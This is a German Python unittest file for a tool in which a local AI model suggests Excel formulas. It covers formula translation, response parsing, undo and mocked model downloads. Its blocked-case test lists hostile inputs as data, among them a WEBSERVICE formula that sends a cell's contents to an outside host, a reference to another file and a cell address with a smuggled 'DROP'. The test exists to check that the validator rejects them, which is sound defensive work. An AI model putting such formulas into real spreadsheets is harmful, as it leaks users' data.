"""Tests ohne Excel und ohne echte KI:  python -m unittest discover -s tests"""

import json
import os
import sys
import unittest

STICK = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(STICK, "app"))

from aufgaben import analyse_prompt, antwort_lesen, blatt_als_text, kandidaten  # noqa: E402
from excel_quelle import DemoQuelle, spalten_buchstabe, spalten_nummer  # noqa: E402


def ki_antwort(*aufgaben):
    return json.dumps({"aufgaben": list(aufgaben)})


def aufgabe(**k):
    basis = {"frage": "Summe bilden", "fundstelle": "A7", "aktion": "formel",
             "ziel_zellen": ["D8"], "inhalt_en": ["=SUM(D2:D4)"],
             "formel_de": "=SUMME(D2:D4)", "erklaerung": "D8 anklicken …"}
    basis.update(k)
    return basis


class Spalten(unittest.TestCase):
    def test_hin_und_zurueck(self):
        for n in (1, 26, 27, 52, 702, 703, 16384):
            self.assertEqual(spalten_nummer(spalten_buchstabe(n)), n)
        self.assertEqual(spalten_buchstabe(28), "AB")


class Erkennen(unittest.TestCase):
    def test_eingebautes_beispiel(self):
        k = dict(kandidaten(DemoQuelle().lesen()))
        self.assertIn("A6", k)
        self.assertIn("A7", k)
        self.assertNotIn("A1", k)  # Überschrift "Artikel" ist keine Aufgabe

    def test_beispiel_xlsx_mit_notiz(self):
        s = DemoQuelle(os.path.join(STICK, "beispiel.xlsx")).lesen()
        k = dict(kandidaten(s))
        self.assertEqual({"F2", "F3", "F4", "F5", "F6", "D1"}, set(k))
        self.assertTrue(k["D1"].startswith("Notiz:"))

    def test_blatt_text_zeilenweise(self):
        t = blatt_als_text(DemoQuelle().lesen())
        self.assertIn("A1: 'Artikel' | B1: 'Menge'", t)
        self.assertIn("BLATTINHALT", analyse_prompt(DemoQuelle().lesen()))


class AntwortPruefen(unittest.TestCase):
    def test_gueltige_formel(self):
        a = antwort_lesen(ki_antwort(aufgabe()), "Tabelle1")[0]
        self.assertIsNone(a["sperrgrund"])
        self.assertEqual(a["blatt"], "Tabelle1")

    def test_json_mit_text_drumherum(self):
        roh = "Hier ist das Ergebnis:\n```json\n" + ki_antwort(aufgabe()) + "\n```\nViel Erfolg!"
        self.assertEqual(len(antwort_lesen(roh, "T")), 1)

    def test_gesperrte_faelle(self):
        faelle = {
            "gesperrte Funktion": aufgabe(inhalt_en=['=WEBSERVICE("http://x.y/?"&A1)']),
            "andere Datei": aufgabe(inhalt_en=["=[geheim.xlsx]Blatt1!A1"]),
            "ungültige Zelladresse": aufgabe(ziel_zellen=["D8; DROP"]),
            "passt nicht": aufgabe(ziel_zellen=["D2", "D3"], inhalt_en=["=B2*C2"]),
            "beginnt nicht mit =": aufgabe(inhalt_en=["SUM(D2:D4)"]),
            "nur Erklärung": aufgabe(aktion="nur_erklaerung", ziel_zellen=[], inhalt_en=[]),
        }
        for erwartet, a in faelle.items():
            grund = antwort_lesen(ki_antwort(a), "T")[0]["sperrgrund"]
            self.assertIsNotNone(grund, erwartet)
            self.assertIn(erwartet.split()[0].lower(), grund.lower(), erwartet)

    def test_dollarzeichen_in_adresse(self):
        a = antwort_lesen(ki_antwort(aufgabe(ziel_zellen=["$D$8"])), "T")[0]
        self.assertEqual(a["ziel_zellen"], ["D8"])
        self.assertIsNone(a["sperrgrund"])

    def test_unbekannte_aktion_wird_erklaerung(self):
        a = antwort_lesen(ki_antwort(aufgabe(aktion="makro")), "T")[0]
        self.assertEqual(a["aktion"], "nur_erklaerung")
        self.assertIsNotNone(a["sperrgrund"])


class SchreibenUndRueckgaengig(unittest.TestCase):
    def test_demo(self):
        q = DemoQuelle()
        q.schreiben("Tabelle1", "D8", "=SUM(D2:D4)")
        q.schreiben("Tabelle1", "A1", "neu")
        self.assertEqual(q.zellinhalt("Tabelle1", "D8"), "=SUM(D2:D4)")
        q.rueckgaengig()
        self.assertEqual(q.zellinhalt("Tabelle1", "A1"), "Artikel")
        q.rueckgaengig()
        self.assertEqual(q.zellinhalt("Tabelle1", "D8"), "")
        self.assertIsNone(q.rueckgaengig())


class DeutscheFormeln(unittest.TestCase):
    """Lokale Modelle schreiben oft deutsch – Excel braucht beim Eintragen Englisch."""

    def test_uebersetzen(self):
        from aufgaben import formel_nach_englisch as f
        faelle = {
            "=SUMME(D2:D4)": "=SUM(D2:D4)",
            "=SVERWEIS(A2;F:G;2;FALSCH)": "=VLOOKUP(A2,F:G,2,FALSE)",
            '=WENN(B2>1,5;"ja; klar";"nein")': '=IF(B2>1.5,"ja; klar","nein")',
            "=RUNDEN(MITTELWERT(B2:B7);2)": "=ROUND(AVERAGE(B2:B7),2)",
            '=zählenwenn(A:A;"x")': '=COUNTIF(A:A,"x")',
            "=WAHR()": "=TRUE()",
            "=SUM(A1,B1)": "=SUM(A1,B1)",  # schon englisch: unverändert
            "Text, kein Wert": "Text, kein Wert",
        }
        for de, en in faelle.items():
            self.assertEqual(f(de), en, de)

    def test_deutsche_antwort_wird_eintragbar(self):
        a = antwort_lesen(ki_antwort(aufgabe(inhalt_en=["=SUMME(D2:D4)"])), "T")[0]
        self.assertEqual(a["inhalt_en"], ["=SUM(D2:D4)"])
        self.assertIsNone(a["sperrgrund"])

    def test_deutsche_gesperrte_funktion(self):
        a = antwort_lesen(ki_antwort(aufgabe(inhalt_en=['=ZELLE("dateiname")'])), "T")[0]
        self.assertIsNotNone(a["sperrgrund"])


class AnzeigeDeutsch(unittest.TestCase):
    """Kleine Modelle mischen englische Formeln in die Erklärung – angezeigt wird immer deutsch."""

    def test_formeln_im_text(self):
        from aufgaben import anzeige_deutsch as a
        self.assertEqual(a("Gib in E15 '=COUNTIF(B2:B7,\"<100\")' ein, dann Enter."),
                         "Gib in E15 '=ZÄHLENWENN(B2:B7;\"<100\")' ein, dann Enter.")
        self.assertEqual(a('=SUMIF(B2:B7,"x, y",D2:D7)+SUM(A1:A3), fertig'),
                         '=SUMMEWENN(B2:B7;"x, y";D2:D7)+SUMME(A1:A3), fertig')
        self.assertEqual(a("=ROUND(B2*1.25,2)"), "=RUNDEN(B2*1,25;2)")
        self.assertEqual(a('=ARBEITSTAG.INTL(B1;90;"0100001";D1:D3)'), '=ARBEITSTAG.INTL(B1;90;"0100001";D1:D3)')
        self.assertEqual(a("Kein Formeltext, A1,B1"), "Kein Formeltext, A1,B1")


class Herunterladen(unittest.TestCase):
    """Download-Logik mit nachgebildeten GitHub/Hugging-Face-Antworten (ohne Internet)."""

    def test_llama_und_beide_gemma_modelle(self):
        import io
        import shutil
        import tempfile
        import zipfile
        from collections import namedtuple
        from unittest import mock
        import ki_herunterladen as k

        tmp = tempfile.mkdtemp()
        try:
            os.makedirs(os.path.join(tmp, "llama"))
            os.makedirs(os.path.join(tmp, "modelle"))
            shutil.copy(os.path.join(STICK, "config.json"), tmp)
            with open(os.path.join(tmp, "modelle", "modell.gguf"), "wb") as f:
                f.write(b"altes qwen")  # soll bei Platzmangel weichen
            puffer = io.BytesIO()
            with zipfile.ZipFile(puffer, "w") as z:
                z.writestr("build/bin/llama-server.exe", b"exe")

            def json_holen(url):
                if "github" in url:
                    # wie bei llama.cpp: neueste Version ohne Programme, Builds als Pre-release
                    return [{"tag_name": "v1.1.1", "assets": [{"name": "nightly-tag.txt", "browser_download_url": "x"}]},
                            {"tag_name": "b13045", "assets": [
                                {"name": "cudart-llama-bin-win-cuda-12.4-x64.zip", "browser_download_url": "u0"},
                                {"name": "llama-b13045-bin-win-cpu-arm64.zip", "browser_download_url": "u1"},
                                {"name": "llama-b13045-bin-win-cuda-12.4-x64.zip", "browser_download_url": "u4"},
                                {"name": "llama-b13045-bin-win-cpu-x64.zip", "browser_download_url": "u2"},
                                {"name": "llama-b13045-bin-ubuntu-x64.tar.gz", "browser_download_url": "u3"}]}]
                if "ggml-org/gemma-3-12b" in url:
                    return {"gated": "auto", "siblings": []}  # gesperrt → nächste Quelle
                return {"gated": False, "cardData": {"license": "gemma"}, "siblings": [
                    {"rfilename": "modell-Q8_0.gguf"},
                    {"rfilename": "modell-Q4_K_M-00001-of-00002.gguf"},
                    {"rfilename": "mmproj-modell-bf16.gguf"},
                    {"rfilename": "mmproj-modell-f16.gguf"},
                    {"rfilename": "modell-Q4_K_M.gguf"}]}

            geladen = []

            def laden(url, ziel):
                geladen.append(url)
                with open(ziel, "wb") as f:
                    f.write(puffer.getvalue() if ziel.endswith(".zip") else b"gguf")

            Platz = namedtuple("Platz", "total used free")
            with mock.patch.multiple(k, STICK=tmp, CONFIG=os.path.join(tmp, "config.json"),
                                     json_holen=json_holen, laden=laden), \
                    mock.patch.object(k.shutil, "disk_usage", return_value=Platz(0, 0, 5e9)), \
                    mock.patch("builtins.print"), mock.patch("sys.argv", ["ki_herunterladen.py"]):
                k.main()
            self.assertEqual(geladen[0], "u2")
            self.assertIn("ggml-org/gemma-3-4b-it-GGUF/resolve/main/mmproj-modell-f16.gguf", geladen[1])
            self.assertIn("ggml-org/gemma-3-4b-it-GGUF/resolve/main/modell-Q4_K_M.gguf", geladen[2])
            self.assertIn("bartowski/google_gemma-3-12b-it-GGUF", geladen[3])  # Ausweichquelle
            for name in ("klein.gguf", "klein-mmproj.gguf", "gross.gguf", "gross-mmproj.gguf"):
                self.assertTrue(os.path.exists(os.path.join(tmp, "modelle", name)), name)
            self.assertFalse(os.path.exists(os.path.join(tmp, "modelle", "modell.gguf")))
            with open(os.path.join(tmp, "config.json"), encoding="utf-8") as f:
                self.assertEqual(json.load(f)["lokal"]["llama_server_exe"], "llama/build/bin/llama-server.exe")
        finally:
            shutil.rmtree(tmp)


class LokaleModelle(unittest.TestCase):
    def test_auswahl_und_bildanfrage(self):
        import tempfile
        from unittest import mock
        import ki

        tmp = tempfile.mkdtemp()
        os.makedirs(os.path.join(tmp, "modelle"))
        for n in ("klein.gguf", "klein-mmproj.gguf", "modell.gguf"):
            open(os.path.join(tmp, "modelle", n), "wb").close()
        with open(os.path.join(STICK, "config.json"), encoding="utf-8") as f:
            cfg = json.load(f)["lokal"]
        with mock.patch.object(ki, "STICK", tmp):
            k = ki.LokaleKI(cfg)
            info = {m["id"]: m for m in k.modell_info()}
            self.assertEqual(set(info), {"schnell", "alt"})  # „gründlich“ fehlt auf dem Stick
            self.assertTrue(info["schnell"]["aktiv"] and info["schnell"]["bilder"])
            self.assertFalse(info["alt"]["bilder"])

            gesendet = {}

            class Antwort:
                def __enter__(self):
                    return self

                def __exit__(self, *a):
                    return False

                def read(self, *a):
                    return json.dumps({"choices": [{"message": {"content": "1. Schritt"}}]}).encode()

            def urlopen(req, timeout=None):
                gesendet.update(json.loads(req.data))
                return Antwort()

            with mock.patch.object(k, "starten"), mock.patch.object(ki.urllib.request, "urlopen", urlopen):
                self.assertEqual(k.bild_fragen("Erkläre", "data:image/jpeg;base64,AAAA"), "1. Schritt")
            inhalt = gesendet["messages"][1]["content"]
            self.assertEqual(inhalt[1], {"type": "image_url", "image_url": {"url": "data:image/jpeg;base64,AAAA"}})

            # Live-Antwort (Server-Sent Events) wird Stück für Stück zusammengesetzt
            class Strom(Antwort):
                def __iter__(self):
                    for t in ["1. ", "Zelle ", "anklicken"]:
                        yield f'data: {json.dumps({"choices": [{"delta": {"content": t}}]})}\n'.encode()
                    yield b"data: [DONE]\n"

            teile = []
            with mock.patch.object(k, "starten"), \
                    mock.patch.object(ki.urllib.request, "urlopen", lambda req, timeout=None: Strom()):
                self.assertEqual(k.fragen("Frage", live=teile.append), "1. Zelle anklicken")
            self.assertEqual(teile[-1], "1. Zelle anklicken")

            k.aktuell = "alt"
            with self.assertRaises(RuntimeError):
                k.bild_fragen("Erkläre", "data:image/jpeg;base64,AAAA")


if __name__ == "__main__":
    unittest.main()
